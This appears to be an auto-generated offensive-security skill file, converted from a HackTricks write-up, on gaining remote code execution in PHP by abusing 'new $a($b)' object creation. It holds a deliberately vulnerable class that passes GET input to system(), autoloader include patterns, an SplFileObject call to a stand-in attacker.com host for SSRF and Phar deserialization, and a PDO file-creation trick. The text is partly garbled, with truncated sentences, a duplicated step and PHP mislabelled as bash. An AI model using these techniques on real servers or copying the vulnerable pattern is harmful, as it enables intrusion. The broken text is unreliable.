---
id: challenge-php-rce-abusing-object-creation-new-get-a-get-b-677611
name: PHP - RCE abusing object creation: new $\ GET\["a"]\($\ GET\["b"])
description: The creation of new arbitrary objects, such as new $_GET"a", can lead to Remote Code Execution (RCE), as detailed in a writeup. This document highlights various strategies for achieving RCE.
category: web
triggers: [php - rce abusing object creation new get a get b, ssrf, unknown, php, rce, abusing, object, creation, new, get]
tools: [strings, file]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-f6bd771fcd57
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# PHP - RCE abusing object creation: new $\ GET\["a"]\($\ GET\["b"])

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-f6bd771fcd57.json` (`TECH-091F4BDE71E25C56`)
**Source validation:** `imported`

## When to use

- PHP - RCE abusing object creation: new $\ GET\["a"]\($\ GET\["b"])
- ssrf
- Unknown

## Steps

### 1. RCE via Custom Classes or Autoloading

The syntax new $a($b) is used to instantiate an object where $a represents the class name and $b is the first argument passed to the constructor. These variables can be sourced from user inputs like GET/POST, where they may be strings or arrays, or from JSON, where they might present as other types. Consider the code snippet below: In this instance, setting $a to App or App2 and $b to a system command (e.g., uname -a) results in the execution of that command. Autoloading functions can be exploit

```bash
class App {
    function __construct ($cmd) {
        system($cmd);
    }
}

class App2 {
    function App2 ($cmd) {
        system($cmd);
    }
}

$a = $_GET['a'];
$b = $_GET['b'];

new $a($b);
```

### 2. RCE via Custom Classes or Autoloading (command 2)

The syntax new $a($b) is used to instantiate an object where $a represents the class name and $b is the first argument passed to the constructor. These variables can be sourced from user inputs like GET/POST, where they may be strings or arrays, or from JSON, where they might present as other types. Consider the code snippet below: In this instance, setting $a to App or App2 and $b to a system command (e.g., uname -a) results in the execution of that command. Autoloading functions can be exploit

```bash
spl_autoload_register(function ($class_name) {
    include './../classes/' . $class_name . '.php';
});

function __autoload($class_name) {
    include $class_name . '.php';
};

spl_autoload_register();
```

### 3. **SSRF + Phar Deserialization**

The SplFileObject class enables SSRF through its constructor, allowing connections to any URL: SSRF can lead to deserialization attacks in versions of PHP before 8.0 using the Phar protocol.

```bash
new SplFileObject('http://attacker.com/');
```

### 4. **Exploiting PDOs**

The PDO class constructor allows connections to databases via DSN strings, potentially enabling file creation or other interactions:

```bash
new PDO("sqlite:/tmp/test.txt")
```

## Placeholders to review

`PDO`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
